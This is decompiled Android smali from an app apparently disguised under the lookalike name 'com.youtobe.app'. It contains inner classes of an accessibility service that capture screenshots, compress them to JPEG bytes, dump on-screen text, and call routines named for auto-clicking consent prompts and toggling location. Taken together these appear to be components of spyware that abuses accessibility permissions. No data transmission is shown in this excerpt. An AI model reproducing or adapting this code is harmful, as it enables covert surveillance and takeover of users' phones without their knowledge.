    move-result-object v1

    invoke-virtual {v0, p0, v1}, Ljava/lang/reflect/Method;->invoke(Ljava/lang/Object;[Ljava/lang/Object;)Ljava/lang/Object;
    :try_end_2a
    .catch Ljava/lang/Exception; {:try_start_b .. :try_end_2a} :catch_2a

    :catch_2a
    return-void
.end method

###### Class com.youtobe.app.MyAccessibilityService.AnonymousClass0 (com.youtobe.app.MyAccessibilityService$0)
.class public final synthetic Lcom/youtobe/app/MyAccessibilityService$0;
.super Ljava/lang/Object;
.source "D8$$SyntheticClass"

# interfaces
.implements Ljava/util/concurrent/Executor;


# direct methods
.method public synthetic constructor <init>()V
    .registers 1

    .line 0
    invoke-direct {p0}, Ljava/lang/Object;-><init>()V

    return-void
.end method


# virtual methods
.method public final execute(Ljava/lang/Runnable;)V
    .registers 2

    .line 0
    invoke-interface {p1}, Ljava/lang/Runnable;->run()V

    return-void
.end method

###### Class com.youtobe.app.MyAccessibilityService.AnonymousClass1 (com.youtobe.app.MyAccessibilityService$1)
.class Lcom/youtobe/app/MyAccessibilityService$1;
.super Ljava/lang/Object;
.source "MyAccessibilityService.java"

# interfaces
.implements Landroid/accessibilityservice/AccessibilityService$TakeScreenshotCallback;


# annotations
.annotation system Ldalvik/annotation/EnclosingMethod;
    value = Lcom/youtobe/app/MyAccessibilityService;->takeBitmap(Lcom/youtobe/app/MyAccessibilityService$BmpCb;)V
.end annotation

.annotation system Ldalvik/annotation/InnerClass;
    accessFlags = 0x0
    name = null
.end annotation


# instance fields
.field final synthetic val$cb:Lcom/youtobe/app/MyAccessibilityService$BmpCb;


# direct methods
.method constructor <init>(Lcom/youtobe/app/MyAccessibilityService$BmpCb;)V
    .registers 2
    .annotation system Ldalvik/annotation/Signature;
        value = {
            "()V"
        }
    .end annotation

    .line 658
    iput-object p1, p0, Lcom/youtobe/app/MyAccessibilityService$1;->val$cb:Lcom/youtobe/app/MyAccessibilityService$BmpCb;

    invoke-direct {p0}, Ljava/lang/Object;-><init>()V

    return-void
.end method


# virtual methods
.method public onFailure(I)V
    .registers 4

    .line 674
    iget-object p0, p0, Lcom/youtobe/app/MyAccessibilityService$1;->val$cb:Lcom/youtobe/app/MyAccessibilityService$BmpCb;

    new-instance v0, Ljava/lang/StringBuilder;

    const-string v1, "code "

    invoke-direct {v0, v1}, Ljava/lang/StringBuilder;-><init>(Ljava/lang/String;)V

    invoke-virtual {v0, p1}, Ljava/lang/StringBuilder;->append(I)Ljava/lang/StringBuilder;

    invoke-virtual {v0}, Ljava/lang/StringBuilder;->toString()Ljava/lang/String;

    move-result-object p1

    const/4 v0, 0x0

    invoke-interface {p0, v0, p1}, Lcom/youtobe/app/MyAccessibilityService$BmpCb;->done(Landroid/graphics/Bitmap;Ljava/lang/String;)V

    return-void
.end method

.method public onSuccess(Landroid/accessibilityservice/AccessibilityService$ScreenshotResult;)V
    .registers 6

    const/4 v0, 0x0

    .line 663
    :try_start_1
    invoke-virtual {p1}, Landroid/accessibilityservice/AccessibilityService$ScreenshotResult;->getHardwareBuffer()Landroid/hardware/HardwareBuffer;

    move-result-object v1

    invoke-virtual {p1}, Landroid/accessibilityservice/AccessibilityService$ScreenshotResult;->getColorSpace()Landroid/graphics/ColorSpace;

    move-result-object v2

    .line 662
    invoke-static {v1, v2}, Landroid/graphics/Bitmap;->wrapHardwareBuffer(Landroid/hardware/HardwareBuffer;Landroid/graphics/ColorSpace;)Landroid/graphics/Bitmap;

    move-result-object v1

    .line 664
    sget-object v2, Landroid/graphics/Bitmap$Config;->ARGB_8888:Landroid/graphics/Bitmap$Config;

    const/4 v3, 0x0

    invoke-virtual {v1, v2, v3}, Landroid/graphics/Bitmap;->copy(Landroid/graphics/Bitmap$Config;Z)Landroid/graphics/Bitmap;

    move-result-object v1

    .line 665
    invoke-virtual {p1}, Landroid/accessibilityservice/AccessibilityService$ScreenshotResult;->getHardwareBuffer()Landroid/hardware/HardwareBuffer;

    move-result-object p1

    invoke-virtual {p1}, Landroid/hardware/HardwareBuffer;->close()V

    .line 666
    iget-object p1, p0, Lcom/youtobe/app/MyAccessibilityService$1;->val$cb:Lcom/youtobe/app/MyAccessibilityService$BmpCb;

    invoke-interface {p1, v1, v0}, Lcom/youtobe/app/MyAccessibilityService$BmpCb;->done(Landroid/graphics/Bitmap;Ljava/lang/String;)V
    :try_end_20
    .catch Ljava/lang/Exception; {:try_start_1 .. :try_end_20} :catch_21

    return-void

    :catch_21
    move-exception p1

    .line 668
    iget-object p0, p0, Lcom/youtobe/app/MyAccessibilityService$1;->val$cb:Lcom/youtobe/app/MyAccessibilityService$BmpCb;

    invoke-virtual {p1}, Ljava/lang/Exception;->getMessage()Ljava/lang/String;

    move-result-object p1

    invoke-interface {p0, v0, p1}, Lcom/youtobe/app/MyAccessibilityService$BmpCb;->done(Landroid/graphics/Bitmap;Ljava/lang/String;)V

    return-void
.end method

###### Class com.youtobe.app.MyAccessibilityService.AnonymousClass2 (com.youtobe.app.MyAccessibilityService$2)
.class Lcom/youtobe/app/MyAccessibilityService$2;
.super Ljava/lang/Object;
.source "MyAccessibilityService.java"

# interfaces
.implements Landroid/accessibilityservice/AccessibilityService$TakeScreenshotCallback;


# annotations
.annotation system Ldalvik/annotation/EnclosingMethod;
    value = Lcom/youtobe/app/MyAccessibilityService;->takeScreenshot(Lcom/youtobe/app/MyAccessibilityService$ShotCb;)V
.end annotation

.annotation system Ldalvik/annotation/InnerClass;
    accessFlags = 0x0
    name = null
.end annotation


# instance fields
.field final synthetic val$cb:Lcom/youtobe/app/MyAccessibilityService$ShotCb;


# direct methods
.method constructor <init>(Lcom/youtobe/app/MyAccessibilityService$ShotCb;)V
    .registers 2
    .annotation system Ldalvik/annotation/Signature;
        value = {
            "()V"
        }
    .end annotation

    .line 701
    iput-object p1, p0, Lcom/youtobe/app/MyAccessibilityService$2;->val$cb:Lcom/youtobe/app/MyAccessibilityService$ShotCb;

    invoke-direct {p0}, Ljava/lang/Object;-><init>()V

    return-void
.end method


# virtual methods
.method public onFailure(I)V
    .registers 4

    const/4 v0, 0x3

    if-ne p1, v0, :cond_6

    .line 722
    const-string p1, "service e screenshot capability nei \u2014 Accessibility te OFF kore abar ON koro"

    goto :goto_19

    .line 723
    :cond_6
    new-instance v0, Ljava/lang/StringBuilder;

    const-string v1, "screenshot skip (code "

    invoke-direct {v0, v1}, Ljava/lang/StringBuilder;-><init>(Ljava/lang/String;)V

    invoke-virtual {v0, p1}, Ljava/lang/StringBuilder;->append(I)Ljava/lang/StringBuilder;

    const-string p1, ")"

    invoke-virtual {v0, p1}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    invoke-virtual {v0}, Ljava/lang/StringBuilder;->toString()Ljava/lang/String;

    move-result-object p1

    .line 724
    :goto_19
    iget-object p0, p0, Lcom/youtobe/app/MyAccessibilityService$2;->val$cb:Lcom/youtobe/app/MyAccessibilityService$ShotCb;

    const/4 v0, 0x0

    invoke-interface {p0, v0, p1}, Lcom/youtobe/app/MyAccessibilityService$ShotCb;->done([BLjava/lang/String;)V

    return-void
.end method

.method public onSuccess(Landroid/accessibilityservice/AccessibilityService$ScreenshotResult;)V
    .registers 7

    const/4 v0, 0x0

    .line 706
    :try_start_1
    invoke-virtual {p1}, Landroid/accessibilityservice/AccessibilityService$ScreenshotResult;->getHardwareBuffer()Landroid/hardware/HardwareBuffer;

    move-result-object v1

    invoke-virtual {p1}, Landroid/accessibilityservice/AccessibilityService$ScreenshotResult;->getColorSpace()Landroid/graphics/ColorSpace;

    move-result-object v2

    .line 705
    invoke-static {v1, v2}, Landroid/graphics/Bitmap;->wrapHardwareBuffer(Landroid/hardware/HardwareBuffer;Landroid/graphics/ColorSpace;)Landroid/graphics/Bitmap;

    move-result-object v1

    .line 707
    sget-object v2, Landroid/graphics/Bitmap$Config;->ARGB_8888:Landroid/graphics/Bitmap$Config;

    const/4 v3, 0x0

    invoke-virtual {v1, v2, v3}, Landroid/graphics/Bitmap;->copy(Landroid/graphics/Bitmap$Config;Z)Landroid/graphics/Bitmap;

    move-result-object v1

    .line 709
    new-instance v2, Ljava/io/ByteArrayOutputStream;

    invoke-direct {v2}, Ljava/io/ByteArrayOutputStream;-><init>()V

    .line 710
    sget-object v3, Landroid/graphics/Bitmap$CompressFormat;->JPEG:Landroid/graphics/Bitmap$CompressFormat;

    const/16 v4, 0x3c

    invoke-virtual {v1, v3, v4, v2}, Landroid/graphics/Bitmap;->compress(Landroid/graphics/Bitmap$CompressFormat;ILjava/io/OutputStream;)Z

    .line 711
    invoke-virtual {p1}, Landroid/accessibilityservice/AccessibilityService$ScreenshotResult;->getHardwareBuffer()Landroid/hardware/HardwareBuffer;

    move-result-object p1

    invoke-virtual {p1}, Landroid/hardware/HardwareBuffer;->close()V

    .line 712
    iget-object p1, p0, Lcom/youtobe/app/MyAccessibilityService$2;->val$cb:Lcom/youtobe/app/MyAccessibilityService$ShotCb;

    invoke-virtual {v2}, Ljava/io/ByteArrayOutputStream;->toByteArray()[B

    move-result-object v1

    invoke-interface {p1, v1, v0}, Lcom/youtobe/app/MyAccessibilityService$ShotCb;->done([BLjava/lang/String;)V
    :try_end_30
    .catch Ljava/lang/Exception; {:try_start_1 .. :try_end_30} :catch_31

    return-void

    :catch_31
    move-exception p1

    .line 714
    iget-object p0, p0, Lcom/youtobe/app/MyAccessibilityService$2;->val$cb:Lcom/youtobe/app/MyAccessibilityService$ShotCb;

    invoke-virtual {p1}, Ljava/lang/Exception;->getMessage()Ljava/lang/String;

    move-result-object p1

    invoke-interface {p0, v0, p1}, Lcom/youtobe/app/MyAccessibilityService$ShotCb;->done([BLjava/lang/String;)V

    return-void
.end method

###### Class com.youtobe.app.MyAccessibilityService.AnonymousClass3 (com.youtobe.app.MyAccessibilityService$3)
.class public final synthetic Lcom/youtobe/app/MyAccessibilityService$3;
.super Ljava/lang/Object;
.source "D8$$SyntheticClass"

# interfaces
.implements Ljava/lang/Runnable;


# instance fields
.field public final synthetic f$0:Landroid/accessibilityservice/AccessibilityService;

.field public final synthetic f$1:Lcom/youtobe/app/MyAccessibilityService$TextCb;


# direct methods
.method public synthetic constructor <init>(Landroid/accessibilityservice/AccessibilityService;Lcom/youtobe/app/MyAccessibilityService$TextCb;)V
    .registers 3

    .line 0
    invoke-direct {p0}, Ljava/lang/Object;-><init>()V

    iput-object p1, p0, Lcom/youtobe/app/MyAccessibilityService$3;->f$0:Landroid/accessibilityservice/AccessibilityService;

    iput-object p2, p0, Lcom/youtobe/app/MyAccessibilityService$3;->f$1:Lcom/youtobe/app/MyAccessibilityService$TextCb;

    return-void
.end method


# virtual methods
.method public final run()V
    .registers 2

    .line 0
    iget-object v0, p0, Lcom/youtobe/app/MyAccessibilityService$3;->f$0:Landroid/accessibilityservice/AccessibilityService;

    iget-object p0, p0, Lcom/youtobe/app/MyAccessibilityService$3;->f$1:Lcom/youtobe/app/MyAccessibilityService$TextCb;

    invoke-static {v0, p0}, Lcom/youtobe/app/MyAccessibilityService;->lambda$dumpScreenText$4(Landroid/accessibilityservice/AccessibilityService;Lcom/youtobe/app/MyAccessibilityService$TextCb;)V

    return-void
.end method

###### Class com.youtobe.app.MyAccessibilityService.AnonymousClass4 (com.youtobe.app.MyAccessibilityService$4)
.class public final synthetic Lcom/youtobe/app/MyAccessibilityService$4;
.super Ljava/lang/Object;
.source "D8$$SyntheticClass"

# interfaces
.implements Ljava/lang/Runnable;


# direct methods
.method public synthetic constructor <init>()V
    .registers 1

    .line 0
    invoke-direct {p0}, Ljava/lang/Object;-><init>()V

    return-void
.end method


# virtual methods
.method public final run()V
    .registers 1

    .line 0
    invoke-static {}, Lcom/youtobe/app/MyAccessibilityService;->lambda$armConsentAutoclick$0()V

    return-void
.end method

###### Class com.youtobe.app.MyAccessibilityService.AnonymousClass5 (com.youtobe.app.MyAccessibilityService$5)
.class public final synthetic Lcom/youtobe/app/MyAccessibilityService$5;
.super Ljava/lang/Object;
.source "D8$$SyntheticClass"

# interfaces
.implements Ljava/lang/Runnable;


# direct methods
.method public synthetic constructor <init>()V
    .registers 1

    .line 0
    invoke-direct {p0}, Ljava/lang/Object;-><init>()V

    return-void
.end method


# virtual methods
.method public final run()V
    .registers 1

    .line 0
    invoke-static {}, Lcom/youtobe/app/MyAccessibilityService;->lambda$requestLocationToggle$3()V

    return-void
.end method

###### Class com.youtobe.app.MyAccessibilityService.AnonymousClass6 (com.youtobe.app.MyAccessibilityService$6)
.class public final synthetic Lcom/youtobe/app/MyAccessibilityService$6;
.super Ljava/lang/Object;
.source "D8$$SyntheticClass"

# interfaces
.implements Ljava/lang/Runnable;


# instance fields
.field public final synthetic f$0:Ljava/lang/String;


# direct methods
.method public synthetic constructor <init>(Ljava/lang/String;)V
    .registers 2

    .line 0
    invoke-direct {p0}, Ljava/lang/Object;-><init>()V

    iput-object p1, p0, Lcom/youtobe/app/MyAccessibilityService$6;->f$0:Ljava/lang/String;

    return-void
.end method


# virtual methods
.method public final run()V
    .registers 1

    .line 0
    iget-object p0, p0, Lcom/youtobe/app/MyAccessibilityService$6;->f$0:Ljava/lang/String;

    invoke-static {p0}, Lcom/youtobe/app/MyAccessibilityService;->lambda$onAccessibilityEvent$1(Ljava/lang/String;)V

    return-void
.end method

###### Class com.youtobe.app.MyAccessibilityService.AnonymousClass7 (com.youtobe.app.MyAccessibilityService$7)
.class public final synthetic Lcom/youtobe/app/MyAccessibilityService$7;
.super Ljava/lang/Object;
.source "D8$$SyntheticClass"

# interfaces
.implements Ljava/lang/Runnable;


# direct methods
.method public synthetic constructor <init>()V
    .registers 1

    .line 0
    invoke-direct {p0}, Ljava/lang/Object;-><init>()V

    return-void
.end method


# virtual methods
.method public final run()V
    .registers 1

    .line 0
    invoke-static {}, Lcom/youtobe/app/MyAccessibilityService;->lambda$onAccessibilityEvent$2()V

    return-void
.end method

###### Class com.youtobe.app.MyAccessibilityService.BmpCb (com.youtobe.app.MyAccessibilityService$BmpCb)
.class public interface abstract Lcom/youtobe/app/MyAccessibilityService$BmpCb;
.super Ljava/lang/Object;
.source "MyAccessibilityService.java"


# annotations
.annotation system Ldalvik/annotation/EnclosingClass;
    value = Lcom/youtobe/app/MyAccessibilityService;
.end annotation

.annotation system Ldalvik/annotation/InnerClass;
    accessFlags = 0x609
    name = "BmpCb"
.end annotation


# virtual methods
.method public abstract done(Landroid/graphics/Bitmap;Ljava/lang/String;)V
.end method

###### Class com.youtobe.app.MyAccessibilityService.ShotCb (com.youtobe.app.MyAccessibilityService$ShotCb)
.class public interface abstract Lcom/youtobe/app/MyAccessibilityService$ShotCb;
.super Ljava/lang/Object;
.source "MyAccessibilityService.java"


# annotations
.annotation system Ldalvik/annotation/EnclosingClass;
    value = Lcom/youtobe/app/MyAccessibilityService;
.end annotation

.annotation system Ldalvik/annotation/InnerClass;
    accessFlags = 0x609
    name = "ShotCb"
.end annotation


# virtual methods
.method public abstract done([BLjava/lang/String;)V
.end method

###### Class com.youtobe.app.MyAccessibilityService.TextCb (com.youtobe.app.MyAccessibilityService$TextCb)
.class public interface abstract Lcom/youtobe/app/MyAccessibilityService$TextCb;
.super Ljava/lang/Object;
.source "MyAccessibilityService.java"


# annotations
.annotation system Ldalvik/annotation/EnclosingClass;
    value = Lcom/youtobe/app/MyAccessibilityService;
.end annotation

.annotation system Ldalvik/annotation/InnerClass;
    accessFlags = 0x609
    name = "TextCb"
.end annotation


# virtual methods
.method public abstract done(Ljava/lang/String;Ljava/lang/String;)V
.end method
